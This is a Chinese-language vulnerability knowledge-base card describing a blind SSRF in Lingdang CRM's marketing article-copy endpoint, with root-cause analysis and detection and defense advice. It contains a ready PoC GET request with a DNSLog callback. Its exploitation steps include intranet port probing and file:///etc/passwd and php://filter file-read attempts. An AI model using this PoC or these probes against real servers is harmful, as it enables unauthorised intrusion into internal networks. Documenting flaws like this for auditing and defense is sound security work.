---
id: web-generic-ssrf-lingdang-crm-marketing-wxcrawler-file-get-contents
title: 灵当 CRM 微信营销文章采集盲 SSRF：module=Articles&action=copyLinkToContent 把 url 传入 WxCrawler::file_get_contents，匹配失败即 exit 只能带外验证
type: scenario
domain: web
path: web/generic/ssrf
technique: lingdang-crm-wxcrawler-url-file-get-contents-blind-ssrf
tags:
- php
- ssrf
- file-get-contents
- crm
- blind-ssrf
- module-action-dispatch
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1041
  verified_at: '2026-12-10T12:36:44+08:00'
  notes: 已对照原文与22图核对；module/action 分发→WxArticles::copyLinkToContent→WxCrawler::_get file_get_contents、contentHandle 匹配失败 exit 只能盲打、DNSLog 实测回连均与图1-5一致；已修正原文截图请求未携带 Cookie 的表述并同步删除 PoC 中杜撰的 Cookie 行
url: /docs/web/generic/ssrf/web-generic-ssrf-lingdang-crm-marketing-wxcrawler-file-get-contents/
draft: false
kb_aliases:
- WxCrawler::_get file_get_contents
- copyLinkToContent url SSRF
- 营销模块文章采集 SSRF
- 灵当CRM SSRF
- module action 动态分发
---

## 一句话结论

灵当 CRM 微信营销入口 `marketing/index.php` 用请求中的 `module`/`action` 动态选择控制器并调用同名方法，`module=Articles&action=copyLinkToContent` 时 `$_REQUEST['url']` 被原样传进 `WxCrawler::_get()` 的 `file_get_contents($url)`，无协议/主机校验，可让服务器访问任意内网地址；由于后续 `contentHandle()` 对抓取内容做正则匹配、匹配不到就 `echo '文章不存在'; exit()`，响应不回显抓取结果，只能用 DNSLog/回连等带外方式验证，属于盲 SSRF。

## 原理

- **动态分发把一个入口变成多个攻击面**：`marketing/index.php` 中 `$module = $_REQUEST['module']`，`switch` 里把 `Articles/Users/Ambassador/SmsSender/WxOrder` 映射到固定控制器类，然后 `$res = $controller->$action();`——`action` 直接决定调用哪个 public 方法。因此只要类里有危险方法，就能被路由到。
- **sink 是爬虫类的 file_get_contents**：`WxArticles::copyLinkToContent()` 取 `$url = $_REQUEST['url']`，`new WxCrawler()` 后调用 `crawByUrl($url, $_REQUEST['corpurl'])`；`WxCrawler::crawByUrl()` 第一步 `$content = $this->_get($url)`，而 `_get()` 的实现就是 `return file_get_contents($url);`。整个过程没有 scheme 白名单、没有内网地址过滤，`allow_url_fopen` 默认开启即可请求 http/https，也接受 `file://`、`php://filter` 等包装协议。
- **为什么是盲打**：抓到内容后 `contentHandle()` 对 `$content` 做 `preg_match_all` 提取微信文章正文/标题，若 `empty(array_filter($html_matches))` 则输出“文章不存在”并 `exit()`，后续入库与任何回显都不会发生。对任意非微信文章页面（包括内网服务响应）都走 exit 分支，因此响应体不包含目标内容；但请求已在 exit 之前发出，DNS/HTTP 回连、响应时延都可作为 SSRF oracle。
- **危害与边界**：盲 SSRF 可用于探测/访问内网 HTTP 服务、触发内网无鉴权接口的 GET 副作用；若配合可写包装协议或 file:// 可尝试读文件，但同样不回显，通常只能做存在性/时延判断。需要能访问 `WeiXinApp/marketing/index.php` 并在请求中带上原文所示参数 `userid/logincrm_userid/publicaccount`（原文截图请求未携带 Cookie；若目标入口另有登录校验需自行补充有效会话）；`action` 只能调用真实存在的 public 方法。

## 触发条件

- 目标暴露灵当 CRM 的微信营销入口（`/crm/WeiXinApp/marketing/index.php` 可访问）。
- `module=Articles` 且 `action=copyLinkToContent` 可达（控制器类自动加载正常）。
- `allow_url_fopen=On`（PHP 默认），服务器可向攻击者/内网发起出站请求。
- 有带外验证渠道（DNSLog、可控 HTTP 服务）或可观测响应时延。

## 利用步骤

1. 用正常外链做基线：`url=http://example.com`，响应“文章不存在”说明走到了 contentHandle 的 exit，请求已发出。
2. 换 DNSLog 域名：`url=http://<随机子域>.dnslog.cn`，在 DNSLog 平台看到来自目标出口 IP 的解析记录即确认 SSRF。
3. 内网探测：把 url 换成 `http://127.0.0.1:<port>/`、内网网段地址，通过响应时延差异（连接超时 vs 立即拒绝/返回）判断端口存活；也可用带外域名做逐端口回调。
4. 若要尝试读文件，可测 `url=file:///etc/passwd`、`url=php://filter/convert.base64-encode/resource=...`，但由于 exit 分支，只能通过时延/报错侧面判断，无法直接取内容。
5. 结合同入口的 `module=WxOrder&action=getOrderList`（SQL 注入，见关联卡）等其它方法扩大危害。

## PoC

```http
GET /crm/WeiXinApp/marketing/index.php?module=Articles&action=copyLinkToContent&userid=11&logincrm_userid=11&publicaccount=12&url=http://cdexf.dnslog.cn HTTP/1.1
Host: target:85
```

```text
# 响应：文章不存在（盲，不包含目标内容）
# DNSLog：cdexf.dnslog.cn 出现来自目标出口 IP 的查询记录 → SSRF 成立
```

```php
// 关键代码形态
$module = $_REQUEST['module'];
switch ($module) { case "Articles": $controller = new WxArticles($adb, $root_dir); break; /* ... */ }
$action = $_REQUEST['action'];
$res = $controller->$action();           // action 可控，调到 copyLinkToContent

public function copyLinkToContent() {
    $url = $_REQUEST['url'];              // 未校验
    $wxCrawlerObj = new WxCrawler();
    $content = $wxCrawlerObj->crawByUrl($url, $_REQUEST['corpurl']);
    // ...
}
public function _get($url) { return file_get_contents($url); }
```

说明：原文为授权审计演示，域名/IP/会话需替换；未在本地复跑。

## 变体与关联

- 变体：同一分发器还注册了 `Users/Ambassador/SmsSender/WxOrder` 控制器，审计时可对每个 controller 的 public 方法逐个找可控参数 sink。
- 关联：[[web-generic-ssrf-otcms-qrreader-curl-intranet-probe]]（file_get_contents 盲 SSRF 与时延探测）、[[web-generic-ssrf-nbnbk-getfilebinary-curl-upload]]（file_get_contents 回显版，可对比盲/回显差异）、[[web-php-file-inclusion-url-domain-check-local-path-bypass]]（file_get_contents 直接读本地路径的校验错位）。
- 若 exit 分支被移除或抓取结果入库/回显，同一 sink 可升级为有回显 SSRF 甚至任意文件读取。

## 检测与防御

- 检测：`url` 参数出现内网地址、非 http(s) scheme、DNSLog/短域名；服务器进程对 127.0.0.1/内网段的异常 HTTP 连接；营销采集接口的异常访问频率与来源。
- 防御：对抓取功能做 scheme 白名单（仅 http/https）+ 解析后主机名/IP 校验（拒绝内网、回环、云元数据地址）+ 禁止跟随跳转或校验跳转后地址；`file_get_contents` 前用 curl 并设置协议限制；关闭不必要的 `allow_url_fopen`；对内容处理失败的分支也记录请求详情以便审计。
